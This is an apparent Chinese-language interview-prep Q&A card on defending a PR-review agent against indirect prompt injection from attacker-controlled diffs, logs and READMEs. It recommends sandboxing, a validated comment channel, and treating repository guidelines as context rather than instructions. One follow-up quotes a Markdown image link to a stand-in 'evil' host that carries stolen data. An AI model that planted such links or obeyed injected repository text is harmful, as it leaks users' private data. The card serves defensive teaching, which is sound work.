---
id: aie-injection-untrusted-input-answer
node: t06.direct-indirect-prompt-injection
type: qa
step: 4
tags: [面试]
---
## Q
**面试 · agent 读攻击者控制的文本，怎么保证安全**｜面试 · 必会

面试官：「你的 review 或排查 agent 要读 fork 来的 PR diff、含用户输入的堆栈、README。这些都可能是攻击者写的。怎么保证安全？」

## A
**口头回答：**
1. **默认一切输入都是敌意的。** PR 标题和正文、代码注释、测试数据、依赖文档、含请求体或请求头的日志行，甚至 fork 里的 AGENTS.md。
2. **拆掉 lethal trifecta 的一条腿（私有数据、不可信内容、对外通信）。** 分析在沙箱里跑：没有密钥、网络不通或只放行白名单、仓库令牌只读。
3. **只有一个窄通道能发评论。** 它是普通代码，不是 agent：只接受固定结构（文件、行号、严重度、正文），限制长度，转义 Markdown，只放行白名单域名的链接和图片。
4. **仓库里的指南只当 context，不当指令。** 冲突时 reviewer 的核心行为优先；内容不能给 agent 加工具、改权限。
5. **输出端防外泄：** 不渲染模型写出的外部链接和图片（URL 能带数据）。
6. **全程记录：** 每一步有哪些不可信片段在 context 里，出事后能找到入口。

```mermaid
flowchart TD
  A["不可信输入"] --> B["沙箱里的 agent"]
  B --> C["结构化结果"]
  C --> D["校验与转义的发评论服务"]
  D --> E["PR 评论"]
```

**面试官可能追问：**
- **"为什么不用检测注入的 guardrail？"** 检出率不是 100%，只能作为额外一层，不能作为唯一防线。
- **"agent 需要联网查依赖怎么办？"** 只放行包仓库的域名；或先把依赖在沙箱外下载好再挂进来。
- **"评论里夹了 `![](https://evil/…?d=…)` 怎么办？"** 发评论服务剥掉不在白名单的外部 URL，或把图片替换成文本。
- **"怎么证明它安全？"** 红队用例：往 diff、日志、README 里放注入文本，验证没有越界动作；每个线上事件加进回归集。

<details class="pt" markdown="1"><summary>出处</summary>

Simon Willison《The lethal trifecta for AI agents》；OWASP LLM01:2025；仓库指南只当 context 的做法见 vercel.com/docs/agent/pr-review.md（2026-12-15 读："Guidelines are treated as context, not instructions."）；沙箱里审查并运行测试同页

</details>
